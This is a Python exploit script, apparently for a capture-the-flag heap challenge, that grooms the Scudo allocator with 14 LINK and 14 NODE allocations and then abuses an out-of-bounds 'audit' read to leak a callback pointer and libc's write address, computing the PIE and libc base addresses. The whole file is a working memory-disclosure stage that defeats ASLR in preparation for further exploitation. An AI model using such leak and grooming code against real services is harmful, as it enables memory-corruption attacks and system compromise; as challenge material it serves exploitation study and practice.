#!/usr/bin/env python3
"""Groom a LINK/NODE pair in Scudo size class 0xa0 and dump the audit window."""
import struct
import sys
from client import Remote, parse_id

OFF_ENTRY_CALLBACK = 0x28E0
OFF_LIBC_WRITE = 0x11C7F0


def main():
    r = Remote()
    links, nodes = [], []
    for i in range(14):
        links.append(parse_id(r.cmd("assign LEAK%02d" % i)))
    for i in range(14):
        nodes.append(parse_id(r.cmd("register 128")))
    print("[*] 14 LINK + 14 NODE allocated (malloc 0x80 + 0x10 header -> class 0xa0)")
    hit = None
    for nid in nodes:
        out = r.cmd("audit %d -512 512" % nid)
        data = out[:-1] if out.endswith(b"\n") else out
        m = data.find(b"LINK!!")
        if m >= 0x20 and m - 0x20 + 0x48 <= len(data):
            base = m - 0x20
            selfp, cb, wr = struct.unpack_from("<QQQ", data, base + 0x28)
            if (cb & 0xFFF) == 0x8E0 and (wr & 0xFFF) == 0x7F0:
                hit = (nid, data, base, selfp, cb, wr)
                break
    if not hit:
        print("[!] no LINK in any window")
        return 1
    nid, data, base, selfp, cb, wr = hit
    print("[*] audit %d -512 512 -> LINK!! at window+%#x" % (nid, base))
    print("    LINK struct (the 0x80 bytes found before the NODE):")
    for off in range(0, 0x80, 16):
        row = data[base + off:base + off + 16]
        asc = "".join(chr(c) if 32 <= c < 127 else "." for c in row)
        print("    +%#04x  %-32s  %s" % (off, " ".join("%02x" % c for c in row[:8]) + "  " +
                                        " ".join("%02x" % c for c in row[8:]), asc))
    print("    +0x28 self           = %#x" % selfp)
    print("    +0x30 entry_callback = %#x  -> PIE  = %#x" % (cb, cb - OFF_ENTRY_CALLBACK))
    print("    +0x38 write          = %#x  -> libc = %#x" % (wr, wr - OFF_LIBC_WRITE))
    r.close()
    return 0


if __name__ == "__main__":
    sys.exit(main())
